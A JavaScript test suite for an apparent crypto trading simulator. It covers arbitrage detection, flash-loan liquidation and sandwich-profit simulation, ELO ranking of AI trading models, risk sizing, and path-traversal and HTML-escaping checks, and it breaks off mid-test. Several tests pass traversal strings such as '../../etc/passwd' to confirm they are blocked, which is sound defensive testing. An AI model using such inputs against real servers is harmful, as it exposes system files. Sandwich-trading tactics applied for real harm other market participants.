#!/usr/bin/env node

/**
 * TRADE ARENA - Unit & Integration Tests
 * Run with: npm test
 */

const { TradingEngine } = require("./trading-engine.js");
const {
  SecurityHelper,
  ArbitrageAnalyzer,
  FlashLoanSimulator,
} = require("./contract-helpers.js");
const {
  CrucibleTest,
  runCrucibleTest,
  calculateRSI,
  calculateATR,
  calculateSMA,
  classifyRegime,
  validateAllRegimes,
} = require("./crucible-test.js");
const { TRADE_OLYMPICS } = require("./trade-olympics.js");
const {
  ARENA_COMPETITION,
  BOT_AI_MODELS,
  MODEL_SELECTION,
  callAIModel,
  getModelConfig,
} = require("./multi-ai-arena.js");
const { calculateSlippage } = require("./real-wallet.js");
const { CrucibleRealTrading } = require("./crucible-real-trading.js");
const {
  createRiskState,
  recordOpportunityResult,
  getRiskAdjustment,
} = require("./arb-risk-engine.js");
const {
  updateBotStateAfterTrade,
  getBotStrategyInsights,
} = require("./ai-strategies.js");
const {
  americanToProbability,
  removeVig,
  findSportsPredictionEdges,
} = require("./sports-odds-arb.js");
const {
  calculateFlashLoanArb,
  scanCrossDexFlashArb,
} = require("./cross-dex-arb-scanner.js");
const { isPathSafe } = require("./proxy.js");
const {
  recordEloMatch,
  checkForEvolution,
  getLeaderAgent,
  calculateMarketOpponentRating,
  eloState,
} = require("./elo-tournament-engine.js");

const tests = [];
let currentSuite = "";
let testFailures = 0;

const expect = (value) => ({
  toBeDefined: () => {
    if (value === undefined || value === null)
      throw new Error('Expected value to be defined');
  },
  toBeTruthy: () => {
    if (!value)
      throw new Error(`Expected ${value} to be truthy`);
  },
  toBe: (expected) => {
    if (value !== expected)
      throw new Error(`Expected ${expected}, got ${value}`);
  },
  toEqual: (expected) => {
    if (JSON.stringify(value) !== JSON.stringify(expected)) {
      throw new Error(
        `Expected ${JSON.stringify(expected)}, got ${JSON.stringify(value)}`,
      );
    }
  },
  toBeGreaterThan: (expected) => {
    if (value <= expected)
      throw new Error(`Expected > ${expected}, got ${value}`);
  },
  toBeGreaterThanOrEqual: (expected) => {
    if (value < expected)
      throw new Error(`Expected >= ${expected}, got ${value}`);
  },
  toBeLessThan: (expected) => {
    if (value >= expected)
      throw new Error(`Expected < ${expected}, got ${value}`);
  },
  toBeLessThanOrEqual: (expected) => {
    if (value > expected)
      throw new Error(`Expected <= ${expected}, got ${value}`);
  },
  toContain: (expected) => {
    if (!value || !value.includes(expected))
      throw new Error(`Expected ${value} to contain ${expected}`);
  },
  toMatch: (pattern) => {
    if (!pattern.test(value))
      throw new Error(`Expected ${value} to match ${pattern}`);
  },
  toThrow: (expectedMessage) => {
    let threw = false;
    let actualError = null;
    try {
      if (typeof value === "function") value();
    } catch (err) {
      threw = true;
      actualError = err;
    }
    if (!threw) throw new Error("Expected function to throw, but it did not");
    if (expectedMessage && !actualError.message.includes(expectedMessage)) {
      throw new Error(`Expected error message to contain '${expectedMessage}', got '${actualError.message}'`);
    }
  },
  rejects: {
    toThrow: async (expectedMessage) => {
      let threw = false;
      let actualError = null;
      try {
        if (typeof value === "function") await value();
        else await value;
      } catch (err) {
        threw = true;
        actualError = err;
      }
      if (!threw) throw new Error("Expected function to throw, but it did not");
      if (expectedMessage && !actualError.message.includes(expectedMessage)) {
        throw new Error(`Expected error message to contain '${expectedMessage}', got '${actualError.message}'`);
      }
    }
  }
});

const describe = (name, fn) => {
  currentSuite = name;
  fn();
};

const it = (name, fn) => {
  tests.push({ suite: currentSuite, name, fn });
};

describe("Trading Engine - Core Logic", () => {
  it("loads the real TradingEngine module", () => {
    const engine = new TradingEngine();
    expect(Array.isArray(engine.bots)).toBe(true);
    expect(engine.riskLimits.maxOpportunityAgeMs).toBe(45000);
  });

  it("filters stablecoins from market pairs", () => {
    const engine = new TradingEngine();
    const pairs = [
      { token: "WETH" },
      { token: "USDC" },
      { token: "ARB" },
      { token: "DAI" },
    ];
    expect(engine.filterStablecoins(pairs).map((pair) => pair.token)).toEqual([
      "WETH",
      "ARB",
    ]);
  });

  it("detects arbitrage opportunities with deterministic exchange prices", async () => {
    const engine = new TradingEngine();
    engine.fetchPrice = async (_token, exchange) =>
      exchange === "uniswap" ? 100 : 101;

    const opportunities = await engine.detectArbitrageOpportunities([
      { token: "WETH", volume: 100000, volatility: 2 },
      { token: "USDC", volume: 100000, volatility: 1 },
    ]);

    expect(opportunities.length).toBe(1);
    expect(opportunities[0].token).toBe("WETH");
    expect(opportunities[0].profitMargin).toBeGreaterThan(0.3);
  });

  it("calculates risk scores inside 0-100", () => {
    const engine = new TradingEngine();
    const risk = engine.calculateRiskScore(5, 0.5);
    expect(risk).toBeGreaterThanOrEqual(0);
    expect(risk).toBeLessThanOrEqual(100);
  });

  it("generates unique IDs", () => {
    const engine = new TradingEngine();
    expect(engine.generateId() === engine.generateId()).toBe(false);
  });
});

describe("Trading Engine - Volatility & Sizing", () => {
  it("calculates volatility from price history", () => {
    const engine = new TradingEngine();
    const analysis = engine.analyzeVolatility([
      2500, 2510, 2520, 2515, 2525, 2530,
    ]);
    expect(analysis.current !== undefined).toBe(true);
    expect(analysis.forecast1h !== undefined).toBe(true);
  });

  it("classifies low and high volatility", () => {
    const engine = new TradingEngine();
    expect(engine.analyzeVolatility([2500, 2501, 2502, 2503, 2504]).trend).toBe(
      "LOW",
    );
    expect(engine.analyzeVolatility([2500, 2700, 2300, 2800, 2200]).trend).toBe(
      "HIGH",
    );
  });

  it("reduces position size in high volatility", () => {
    const engine = new TradingEngine();
    const lowVol = engine.calculatePositionSize(10, 2, 10);
    const highVol = engine.calculatePositionSize(10, 8, 10);
    expect(parseFloat(lowVol.size)).toBeGreaterThan(parseFloat(highVol.size));
    expect(lowVol.riskReward).toBe(2.5);
  });
});

describe("Trading Engine - Signal & Execution", () => {
  it("generates buy signals for oversold conditions", () => {
    const engine = new TradingEngine();
    const signal = engine.generateTradeSignal({
      price: 2500,
      volume: 100000,
      rsi: 25,
      macd: { histogram: 0.5, prevHistogram: 0.4 },
      bollinger: { upper: 2600, lower: 2400, middle: 2500 },
    });
    expect(signal.action).toBe("BUY");
  });

  it("generates sell signals for overbought conditions", () => {
    const engine = new TradingEngine();
    const signal = engine.generateTradeSignal({
      price: 2500,
      volume: 100000,
      rsi: 85,
      macd: { histogram: -0.5, prevHistogram: -0.4 },
      bollinger: { upper: 2600, lower: 2400, middle: 2500 },
    });
    expect(signal.action).toBe("SELL");
  });

  it("records profitable paper trade execution", async () => {
    const engine = new TradingEngine();
    const bot = {
      id: engine.generateId(),
      name: "Test Bot",
      amount: 10,
      risk: "Moderate (5x leverage)",
    };
    const trade = await engine.executeTrade(bot, {
      type: "ARBITRAGE",
      profitMargin: 0.8,
      volatility: 2,
      buyPrice: 2500,
      sellPrice: 2525,
      timestamp: Date.now(),
      ttl: 45000,
    });

    expect(trade.botId).toBe(bot.id);
    expect(trade.status).toBe("CLOSED");
    expect(Number(trade.profit)).toBeGreaterThan(0);
  });

  it("expires stale opportunities before execution", async () => {
    const engine = new TradingEngine();
    const bot = {
      id: engine.generateId(),
      name: "Expiry Bot",
      amount: 10,
      risk: "Moderate (5x leverage)",
    };
    const trade = await engine.executeTrade(bot, {
      type: "ARBITRAGE",
      profitMargin: 1,
      volatility: 2,
      timestamp: Date.now() - 60000,
      ttl: 45000,
    });

    expect(trade.status).toBe("EXPIRED");
    expect(trade.profit).toBe(0);
  });
});

describe("Contract Helpers - Security & Simulation", () => {
  it("identifies stablecoins", () => {
    expect(SecurityHelper.isStablecoin("USDC")).toBe(true);
    expect(SecurityHelper.isStablecoin("USDT")).toBe(true);
    expect(SecurityHelper.isStablecoin("DAI")).toBe(true);
    expect(SecurityHelper.isStablecoin("ETH")).toBe(false);
  });

  it("assesses MEV risk and recommendations", () => {
    expect(
      SecurityHelper.analyzeMEVRisk({
        amountIn: 50,
        volatility: 8,
        liquidity: 50000,
      }).recommendation,
    ).toBe("WAIT");
    expect(
      SecurityHelper.analyzeMEVRisk({
        amountIn: 1,
        volatility: 2,
        liquidity: 5000000,
      }).recommendation,
    ).toBe("PROCEED");
  });

  it("estimates higher slippage for larger or lower-liquidity trades", () => {
    const small = SecurityHelper.estimateSlippage(1, 1000000, 3);
    const large = SecurityHelper.estimateSlippage(100, 1000000, 3);
    const lowLiq = SecurityHelper.estimateSlippage(10, 100000, 3);
    const highLiq = SecurityHelper.estimateSlippage(10, 10000000, 3);

    expect(large).toBeGreaterThan(small);
    expect(lowLiq).toBeGreaterThan(highLiq);
  });

  it("validates contract interaction inputs", () => {
    const valid = SecurityHelper.validateContractInteraction(
      "0x4200000000000000000000000000000000000006",
      "transfer",
      [],
    );
    const invalid = SecurityHelper.validateContractInteraction(
      "not-an-address",
      "transfer",
      [],
    );

    expect(valid.valid).toBe(true);
    expect(invalid.valid).toBe(false);
  });

  it("prevents path traversal directory escape", () => {
    const path = require("path");
    const baseDir = __dirname;

    const isPathSafe = (filepath) => {
      if (!filepath || typeof filepath !== "string") return false;
      const fullPath = path.resolve(baseDir, filepath);
      const relative = path.relative(baseDir, fullPath);
      return !relative.startsWith("..") && !path.isAbsolute(relative);
    };

    expect(isPathSafe("index.html")).toBe(true);
    expect(isPathSafe("./strategies/loader.js")).toBe(true);
    expect(isPathSafe("../../../etc/passwd")).toBe(false);
    expect(isPathSafe("/etc/passwd")).toBe(false);
  });
});

describe("Arbitrage & Flash Loan Simulators", () => {
  it("identifies viable arbitrage after fees", () => {
    const profitable = ArbitrageAnalyzer.calculateArbitrage(
      2500,
      2700,
      10000,
      1,
    );
    const unprofitable = ArbitrageAnalyzer.calculateArbitrage(
      2500,
      2501,
      10000,
      1,
    );

    expect(profitable.isViable).toBe(true);
    expect(Number(unprofitable.netProfit)).toBeLessThan(0);
  });

  it("detects triangular arbitrage", () => {
    const arb = ArbitrageAnalyzer.findTriangularArbitrage({
      "ETH/USD": 2500,
      "USD/USDC": 1,
      "USDC/ETH": 0.000401,
    });
    expect(arb.opportunity).toBe(true);
  });

  it("calculates flash loan liquidation and sandwich metrics", () => {
    const liquidation = FlashLoanSimulator.simulateLiquidation(100, 50, 2500);
    const sandwich = FlashLoanSimulator.simulateSandwich(100, 50, 100);

    expect(liquidation.flashLoanFee).toBe((100 * 0.0009).toFixed(4));
    expect(Number(liquidation.profit)).toBeGreaterThan(0);
    expect(Number(sandwich.totalProfit)).toBeGreaterThan(0);
  });
});

describe("Crucible Regime Coverage", () => {
  it("calculates RSI, ATR, and SMA indicators", () => {
    const closes = [
      101, 103, 102, 104, 106, 105, 107, 109, 108, 110, 111, 109, 108, 107, 106,
    ];
    const highs = [
      102, 104, 103, 105, 107, 106, 108, 110, 109, 111, 112, 110, 109, 108, 107,
    ];
    const lows = [
      99, 101, 100, 102, 104, 103, 105, 107, 105, 108, 109, 107, 106, 105, 104,
    ];

    expect(calculateRSI(closes, 14)).toBeGreaterThanOrEqual(0);
    expect(calculateRSI(closes, 14)).toBeLessThanOrEqual(100);
    expect(calculateATR(highs, lows, closes, 14)).toBeGreaterThan(0);
    expect(calculateSMA(closes, 5)).toBe(108.2);
  });

  it("classifies every required market regime", () => {
    expect(classifyRegime(65, 2, 110, 105)).toBe("BULL");
    expect(classifyRegime(35, 2, 100, 105)).toBe("BEAR");
    expect(classifyRegime(50, 6, 105, 105)).toBe("HIGH_VOL");
    expect(classifyRegime(50, 2, 105, 105)).toBe("CHOP");
  });

  it("passes the all-regime Crucible coverage validator", () => {
    const coverage = validateAllRegimes();
    expect(coverage.passed).toBe(true);
    expect(coverage.regimes.sort()).toEqual(
      ["BEAR", "BULL", "CHOP", "HIGH_VOL"].sort(),
    );
  });

  it("runs a fast Crucible paper test with strict risk accounting", async () => {
    CrucibleTest.config.verbose = false;
    CrucibleTest.config.verifyResults = true;
    await runCrucibleTest(2, 0);

    expect(CrucibleTest.trades.length).toBe(2);
    CrucibleTest.trades.forEach((trade) => {
      expect(trade.verified).toBe(true);
      expect([30, -10, 0]).toContain(trade.pnl);
    });
  });
});

describe("ELO Tournament Engine Optimization & Rating Logic", () => {
  it("calculates market opponent rating without intermediate array allocations", () => {
    global.closedTrades = Array.from({ length: 30 }, (_, i) => ({
      isWin: i % 2 === 0,
    }));

    try {
      const rating = calculateMarketOpponentRating();
      expect(rating).toBe(1200);
    } finally {
      delete global.closedTrades;
    }
  });

  it("identifies leader agent and calculates evolution thresholds accurately", () => {
    eloState.agents.mom.rating = 1350;
    eloState.agents.vol.rating = 1100;
    eloState.agents.pol.rating = 1200;

    expect(getLeaderAgent()).toBe("mom");

    eloState.agents.mom.matches = 10;
    eloState.agents.vol.matches = 10;
    eloState.agents.pol.matches = 10;
    eloState.agents.sen.matches = 10;
    eloState.agents.risk.matches = 10;

    const evolved = checkForEvolution();
    expect(evolved).toBe(true);
    expect(eloState.generation).toBeGreaterThan(0);
    expect(eloState.history.length).toBeGreaterThan(0);
    expect(eloState.history.at(-1).leader).toBe("mom");
  });

  it("benchmarks recordEloMatch execution speed without array allocations", () => {
    const start = Date.now();
    for (let i = 0; i < 1000; i++) {
      recordEloMatch("mom", i % 2 === 0);
    }
    const duration = Date.now() - start;
    expect(duration).toBeLessThan(50);
  });
});

describe("Self-Evolving ELO Tournament System", () => {
  const tournamentModels = [
    { name: "ALPHA", provider: "test", elo: 1200 },
    { name: "BETA", provider: "test", elo: 1200 },
    { name: "GAMMA", provider: "test", elo: 1200 },
  ];

  it("initializes brackets and normalized global weights", () => {
    const summary = TRADE_OLYMPICS.reset({
      models: tournamentModels,
      persist: false,
      silent: true,
    });

    expect(summary.totalModels).toBe(3);
    expect(summary.totalBrackets).toBe(
      TRADE_OLYMPICS.METHODS.length *
        TRADE_OLYMPICS.TOKENS.length *
        TRADE_OLYMPICS.EDGE_TIERS.length,
    );

    const assignment = TRADE_OLYMPICS.getModelForTrade("ARBITRAGE", "BTC", 2);
    expect(assignment.isOlympics).toBe(true);
    expect(["ALPHA", "BETA", "GAMMA"].includes(assignment.model)).toBe(true);

    const weights = TRADE_OLYMPICS.getGlobalWeights();
    const totalWeight = weights.reduce((sum, item) => sum + item.weight, 0);

    expect(weights.length).toBe(3);
    expect(totalWeight).toBeGreaterThan(0.999);
    expect(totalWeight).toBeLessThan(1.001);
  });

  it("evolves ELO standings and global weights after tournaments", () => {
    TRADE_OLYMPICS.reset({
      models: tournamentModels,
      persist: false,
      silent: true,
    });

    const tournament = TRADE_OLYMPICS.runEloTournament({
      rounds: 2,
      random: () => 0.9,
    });
    const leaderboard = TRADE_OLYMPICS.getEloLeaderboard();
    const weights = TRADE_OLYMPICS.getGlobalWeights();

    expect(tournament.matches.length).toBe(6);
    expect(TRADE_OLYMPICS.MATCH_LOG.length).toBe(6);
    expect(leaderboard[0].elo).toBeGreaterThan(1200);
    expect(weights[0].model).toBe(leaderboard[0].model);
    expect(weights[0].weight).toBeGreaterThan(
      weights[weights.length - 1].weight,
    );
  });

  it("records trade matchups into bracket stats and ELO ratings", () => {
    TRADE_OLYMPICS.reset({
      models: tournamentModels.slice(0, 2),
      persist: false,
      silent: true,
    });

    const assignment = TRADE_OLYMPICS.getModelForTrade("SPOT LONG", "ETH", 2);
    const opponent = assignment.model === "ALPHA" ? "BETA" : "ALPHA";
    const beforeElo = TRADE_OLYMPICS.STANDINGS[assignment.model].elo;
    const entry = TRADE_OLYMPICS.recordTrade(assignment.bracket, {
      outcome: "WIN",
      pnl: 25,
      edge: 2,
      model: assignment.model,
      opponentModel: opponent,
      opponentPnl: -10,
    });

    expect(entry.outcome).toBe("WIN");
    expect(TRADE_OLYMPICS.BRACKETS[assignment.bracket].trades).toBe(1);
    expect(TRADE_OLYMPICS.BRACKETS[assignment.bracket].wins).toBe(1);
    expect(TRADE_OLYMPICS.STANDINGS[assignment.model].totalTrades).toBe(1);
    expect(TRADE_OLYMPICS.STANDINGS[assignment.model].elo).toBeGreaterThan(
      beforeElo,
    );
  });
});

describe("Multi-AI Arena Global Weights", () => {
  it("loads ELO model metadata for weighted model selection", () => {
    expect(getModelConfig("gpt-5-turbo").elo).toBe(1400);
    expect(getModelConfig("qwen-72b").elo).toBe(1090);

    const originalRandom = Math.random;
    Math.random = () => 0;
    try {
      expect(MODEL_SELECTION.eloWeighted()).toBe("gpt-5-turbo");
    } finally {
      Math.random = originalRandom;
    }
  });

  it("records model outcomes into arena competition stats", async () => {
    ARENA_COMPETITION.modelStats = {};
    Object.keys(BOT_AI_MODELS).forEach((botId) => delete BOT_AI_MODELS[botId]);

    const originalRandom = Math.random;
    Math.random = () => 0.01;
    try {
      const decision = await callAIModel(
        [
          {
            symbol: "ETH",
            current_price: 2500,
            price_change_percentage_24h: 1,
            total_volume: 1000000000,
          },
        ],
        100,
        42,
      );

      const stats = ARENA_COMPETITION.modelStats[decision.aiModel];
      expect(stats.baseTrades).toBe(1);
      expect(stats.wins).toBe(1);
      expect(stats.eloRating).toBe(getModelConfig(decision.aiModel).elo);
    } finally {
      Math.random = originalRandom;
    }
  });
});

describe("AI Strategies Adaptive Sizing & Report Aggregation Optimization", () => {
  it("computes bot strategy insights without array allocation errors", () => {
    const strategy = {
      tradesCount: 0,
      consecutiveLosses: 0,
      consecutiveWins: 0,
      recentPnL: [10, -5, 15, 20, -10],
      sessionPnL: 30,
      riskMultiplier: 1.0,
      methodBias: { "SPOT LONG": { wins: 3, losses: 2, avgPnL: 6 } },
      profile: "BALANCED",
      adaptiveEdgeAdjustment: 1.0,
    };

    updateBotStateAfterTrade(strategy, { method: "SPOT LONG" }, 12, 10);
    expect(strategy.tradesCount).toBe(1);
    expect(strategy.recentPnL.length).toBe(6);

    const insights = getBotStrategyInsights(strategy);
    expect(insights.sessionPnL).toBe("42.00");
    expect(insights.recentWinRate).toBe("66.7%");
    expect(insights.avgRecentPnL).toBe("$7.00");
    expect(insights.bestPerformingMethod).toBe("SPOT LONG");
  });

  it("generates CrucibleRealTrading report cleanly in single pass without errors", async () => {
    await CrucibleRealTrading.init({ startingBalance: 100, enableAILearning: true });
    CrucibleRealTrading.startTime = Date.now() - 1000;
    CrucibleRealTrading.endTime = Date.now();

    CrucibleRealTrading.tradeState.currentBalance = 103.5;
    CrucibleRealTrading.trades = [
      { executed: true, isWin: true, pnlAUD: 5.5, balanceAfter: 105.5, timestamp: new Date(), crypto: "ETH", direction: "LONG", strategy: "MOMENTUM_LONG" },
      { executed: true, isWin: false, pnlAUD: -2.0, balanceAfter: 103.5, timestamp: new Date(), crypto: "BTC", direction: "SHORT", strategy: "MOMENTUM_SHORT" }
    ];

    const report = await CrucibleRealTrading.generateReport();
    expect(report.totalPnL).toBe(3.5);
    expect(report.finalBalance).toBe(103.5);
    expect(report.winRate).toBe(50);
    expect(report.profitFactor).toBe(2.75);
    expect(report.trades).toBe(2);
  });
});

describe("Live-Data Trade Logic Safety & Self-Correction", () => {
  it("resets real-trading session state before each run", async () => {
    await CrucibleRealTrading.init({ startingBalance: 75, enableAILearning: true });
    CrucibleRealTrading.tradeState.wins = 99;
    CrucibleRealTrading.aiState.riskMultiplier = 0.5;
    CrucibleRealTrading.aiState.adjustments.push({ reason: "test" });

    await CrucibleRealTrading.init({ startingBalance: 50, enableAILearning: true });

    expect(CrucibleRealTrading.tradeState.currentBalance).toBe(50);
    expect(CrucibleRealTrading.tradeState.wins).toBe(0);
    expect(CrucibleRealTrading.tradeState.losses).toBe(0);
    expect(CrucibleRealTrading.aiState.riskMultiplier).toBe(1);
    expect(CrucibleRealTrading.aiState.adjustments.length).toBe(0);
  });

  it("tracks bad trades and self-corrects risk exposure", async () => {
    await CrucibleRealTrading.init({ startingBalance: 50, enableAILearning: true });

    const crypto = { symbol: "ETH" };
    const indicators = {
      currentPrice: 2500,
      volatility: 2,
      rsi: 72,
      momentum: -1.2,
      trendStrength: -2,
    };
    const signals = {
      strategy: "MOMENTUM_SHORT",
      direction: "SHORT",
      confidence: 80,
    };

    const originalRandom = Math.random;
    Math.random = () => 0.99; // force stop-loss path
    try {
      for (let i = 0; i < 4; i++) {
        const size = CrucibleRealTrading.calculatePositionSize(indicators, signals);
        await CrucibleRealTrading.executeTrade(crypto, indicators, signals, size);
      }
    } finally {
      Math.random = originalRandom;
    }

    const perf = CrucibleRealTrading.aiState.strategyPerformance.MOMENTUM_SHORT;
    expect(perf.losses).toBe(4);
    expect(perf.consecutiveLosses).toBe(4);
    expect(CrucibleRealTrading.aiState.entryAdaptation).toBeLessThan(1);
    expect(CrucibleRealTrading.aiState.riskMultiplier).toBeLessThan(1);
    expect(CrucibleRealTrading.aiState.adjustments.length).toBeGreaterThan(0);
    expect(CrucibleRealTrading.aiState.adjustments.at(-1).reason).toBe(
      "underperforming_strategy",
    );
  });

  it("keeps drawdown-based position sizing non-negative", async () => {
    await CrucibleRealTrading.init({ startingBalance: 50, enableAILearning: true });
    CrucibleRealTrading.tradeState.maxDrawdownPercent = 40;

    const size = CrucibleRealTrading.calculatePositionSize(
      { volatility: 6 },
      { confidence: 80 },
    );

    expect(size).toBeGreaterThanOrEqual(0);
    expect(size).toBeLessThanOrEqual(CrucibleRealTrading.tradeState.equity * 0.5);
  });

  it("caps live wallet slippage estimates before any order is sent", () => {
    const slippage = calculateSlippage(1000, 25, "PERP SHORT");

    expect(Number(slippage.percent)).toBeLessThanOrEqual(2);
    expect(slippage.method).toBe("PERP SHORT");
  });
});

describe("Cross-Market Arbitrage Dry Run Scanners", () => {
  it("converts odds, removes vig, and finds sports prediction-market edge", () => {
    expect(Number(americanToProbability(-150).toFixed(4))).toBe(0.6);

    const fair = removeVig([
      { name: "Team A", price: -150 },
      { name: "Team B", price: 130 },
    ]);
    const fairTotal = fair.reduce((sum, outcome) => sum + outcome.fairProbability, 0);
    expect(fairTotal).toBeGreaterThan(0.999);
    expect(fairTotal).toBeLessThan(1.001);

    const riskState = createRiskState({ minNetEdge: 0.03, minNetProfitUSD: 1 });
    const opportunities = findSportsPredictionEdges({
      riskState,
      sportsbookEvents: [
        {
          id: "game-1",
          sport_key: "basketball_nba",
          home_team: "Team A",
          away_team: "Team B",
          bookmakers: [
            {
              key: "sharp",
              markets: [
                {
                  key: "h2h",
                  outcomes: [
                    { name: "Team A", price: -160 },
                    { name: "Team B", price: 140 },
                  ],
                },
              ],
            },
          ],
        },
      ],
      predictionMarkets: [
        {
          eventId: "game-1",
          outcome: "Team A",
          yesPrice: 0.54,
          noPrice: 0.47,
          liquidityUSD: 5000,
        },
      ],
      config: { minNetEdge: 0.03, minLiquidityUSD: 1000, maxSizeUSD: 100 },
    });

    expect(opportunities.length).toBe(1);
    expect(opportunities[0].side).toBe("YES");
    expect(opportunities[0].status).toBe("CANDIDATE");
    expect(opportunities[0].netEdge).toBeGreaterThan(0.03);
    expect(opportunities[0].executionMode).toBe("PREFUNDED_USDC");
  });

  it("calculates viable cross-DEX flash-loan arbitrage after all costs", async () => {
    const economics = calculateFlashLoanArb({
      borrowAmountUSD: 10000,
      buyQuote: { amountOut: 5, slippageUSD: 1 },
      sellQuote: { amountOut: 10045, slippageUSD: 1 },
      config: { gasUSD: 3, mevBufferUSD: 2, minNetProfitUSD: 10, minROI: 0.0015 },
    });

    expect(economics.netProfitUSD).toBeGreaterThan(10);
    expect(economics.isViable).toBe(true);

    const quoteProvider = async ({ dex, side, amountIn }) => {
      if (side === "buy") {
        return {
          dex,
          amountOut: amountIn / 2000,
          slippageUSD: 1,
          liquidityUSD: 250000,
          timestamp: 1000,
        };
      }
      return {
        dex,
        amountOut: amountIn * 2009,
        slippageUSD: 1,
        liquidityUSD: 250000,
        timestamp: 1000,
      };
    };

    const opportunities = await scanCrossDexFlashArb({
      quoteProvider,
      tokens: [{ symbol: "USDC" }, { symbol: "WETH" }],
      dexes: ["Uniswap", "Aerodrome"],
      borrowAmountsUSD: [10000],
      riskState: createRiskState({ minNetProfitUSD: 10, minNetEdge: 0.0015, maxTradeSizeUSD: 20000 }),
      config: { gasUSD: 3, mevBufferUSD: 2, minNetProfitUSD: 10, minROI: 0.0015 },
      now: 1000,
    });

    expect(opportunities.length).toBeGreaterThan(0);
    expect(opportunities[0].status).toBe("CANDIDATE");
    expect(opportunities[0].dryRunOnly).toBe(true);
    expect(opportunities[0].executionMode).toBe("FLASH_LOAN");
  });

  it("self-corrects and cools down arbitrage strategies after losses", () => {
    const now = Date.now();
    const riskState = createRiskState({ cooldownMs: 60000 });

    recordOpportunityResult(
      riskState,
      {
        strategy: "CROSS_DEX_FLASH_LOAN_ARB",
        netPnlUSD: -12,
        estimatedSlippageUSD: 1,
        actualSlippageUSD: 2,
      },
      now,
    );
    recordOpportunityResult(
      riskState,
      { strategy: "CROSS_DEX_FLASH_LOAN_ARB", netPnlUSD: -8 },
      now + 1,
    );

    const adjustment = getRiskAdjustment(riskState, "CROSS_DEX_FLASH_LOAN_ARB", now + 2);
    expect(adjustment.blocked).toBe(true);
    expect(adjustment.reasons).toContain("strategy_cooldown");
    expect(adjustment.riskMultiplier).toBeLessThan(1);
    expect(adjustment.minEdgeBump).toBeGreaterThan(0);
  });
});

describe("Performance", () => {
  it("computes Trade Olympics summary quickly via single-pass standings aggregation (getSummary benchmark)", () => {
    TRADE_OLYMPICS.initialize({ silent: true });
    const summary = TRADE_OLYMPICS.getSummary();
    expect(summary.totalBrackets).toBe(480);
    expect(summary.totalModels).toBeGreaterThan(0);
    expect(summary.topModel).toBeDefined();

    const start = Date.now();
    for (let i = 0; i < 10000; i++) {
      TRADE_OLYMPICS.getSummary();
    }
    const elapsed = Date.now() - start;
    expect(elapsed).toBeLessThan(100);
  });

  it("generates IDs and computes indicators quickly", () => {
    const engine = new TradingEngine();
    const prices = Array(500)
      .fill(2500)
      .map((price, index) => price + Math.sin(index) * 50);
    const start = Date.now();

    for (let i = 0; i < 1000; i++) engine.generateId();
    engine.analyzeVolatility(prices);
    for (let i = 0; i < 100; i++) engine.calculatePositionSize(10, 3, 5);

    expect(Date.now() - start).toBeLessThan(150);
  });

  it("records ELO matches quickly without allocating intermediate arrays", () => {
    const { recordEloMatch, eloState } = require("./elo-tournament-engine.js");
    global.closedTrades = Array.from({ length: 50 }, (_, i) => ({ isWin: i % 2 === 0 }));

    const start = Date.now();
    const agents = ["mom", "vol", "pol", "sen", "risk"];
    for (let i = 0; i < 2000; i++) {
      const agent = agents[i % 5];
      recordEloMatch(agent, i % 2 === 0);
    }

    expect(Date.now() - start).toBeLessThan(100);
    expect(eloState.agents.mom.matches).toBeGreaterThan(0);
  });

  it("skips DOM innerHTML assignment when bot pad states are unchanged (renderPadGrid benchmark)", () => {
    const { renderPadGrid, tradingEngine } = require("./trading-engine.js");
    let innerHTMLWrites = 0;

    const mockPadGrid = {
      _innerHTML: "",
      childElementCount: 0,
      set innerHTML(val) {
        innerHTMLWrites++;
        this._innerHTML = val;
        this.childElementCount = 3;
      },
      get innerHTML() {
        return this._innerHTML;
      }
    };

    const originalDocument = global.document;
    global.document = {
      getElementById: (id) => {
        if (id === "padGrid") return mockPadGrid;
        if (id === "matrixCount") return {};
        return null;
      }
    };

    tradingEngine.bots = [
      { id: "bot-1", totalProfit: 15.5 },
      { id: "bot-2", totalProfit: -2.3 },
      { id: "bot-3", totalProfit: 0.0 }
    ];

    try {
      // First call renders HTML
      renderPadGrid();
      expect(innerHTMLWrites).toBe(1);

      // 1000 subsequent calls with identical state are skipped by dirty checking
      const start = Date.now();
      for (let i = 0; i < 1000; i++) {
        renderPadGrid();
      }
      const elapsed = Date.now() - start;

      expect(innerHTMLWrites).toBe(1); // 0 extra DOM writes
      expect(elapsed).toBeLessThan(50); // fast skip
    } finally {
      if (originalDocument !== undefined) global.document = originalDocument;
      else delete global.document;
    }
  });
});

describe("Path Traversal Protection (proxy.js)", () => {
  const baseDir = __dirname;

  it("allows valid relative file paths inside baseDir", () => {
    expect(isPathSafe(baseDir, "proxy.js")).toBe(true);
    expect(isPathSafe(baseDir, "src/index.js")).toBe(true);
    expect(isPathSafe(baseDir, ".jules/sentinel.md")).toBe(true);
  });

  it("blocks path traversal attempts attempting to exit baseDir", () => {
    expect(isPathSafe(baseDir, "../package.json")).toBe(false);
    expect(isPathSafe(baseDir, "../../etc/passwd")).toBe(false);
    expect(isPathSafe(baseDir, "..")).toBe(false);
  });

  it("blocks absolute paths outside baseDir", () => {
    expect(isPathSafe(baseDir, "/etc/passwd")).toBe(false);
    expect(isPathSafe(baseDir, "/var/log/syslog")).toBe(false);
  });

  it("handles null, undefined, or empty inputs safely", () => {
    expect(isPathSafe(baseDir, null)).toBe(false);
    expect(isPathSafe(baseDir, undefined)).toBe(false);
    expect(isPathSafe(baseDir, "")).toBe(false);
  });
});

// ─────────────────────────────────────────────────────────
// escapeHTML is defined inside index.html as a browser script
// and is not a Node module, so we replicate the implementation
// here to enable unit-testing without a browser environment.
// Keep this definition in sync with index.html:1304-1312.
// ─────────────────────────────────────────────────────────
const escapeHTML = (str) => {
  if (!str) return '';
  return String(str)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#039;');
};

describe("escapeHTML - XSS Prevention (index.html:1304)", () => {
  // ── Falsy / edge input ──────────────────────────────────
  it("returns empty string for null", () => {
    expect(escapeHTML(null)).toBe('');
  });

  it("returns empty string for undefined", () => {
    expect(escapeHTML(undefined)).toBe('');
  });

  it("returns empty string for empty string", () => {
    expect(escapeHTML('')).toBe('');
  });

  it("returns empty string for 0 (falsy number)", () => {
    expect(escapeHTML(0)).toBe('');
  });

  it("returns empty string for false", () => {
    expect(escapeHTML(false)).toBe('');
  });

  // ── Plain / safe input passes through unchanged ─────────
  it("passes plain ASCII text through unchanged", () => {
    expect(escapeHTML('BULL')).toBe('BULL');
  });

  it("passes alphanumeric mode string through unchanged", () => {
    expect(escapeHTML('HIGH_VOL')).toBe('HIGH_VOL');
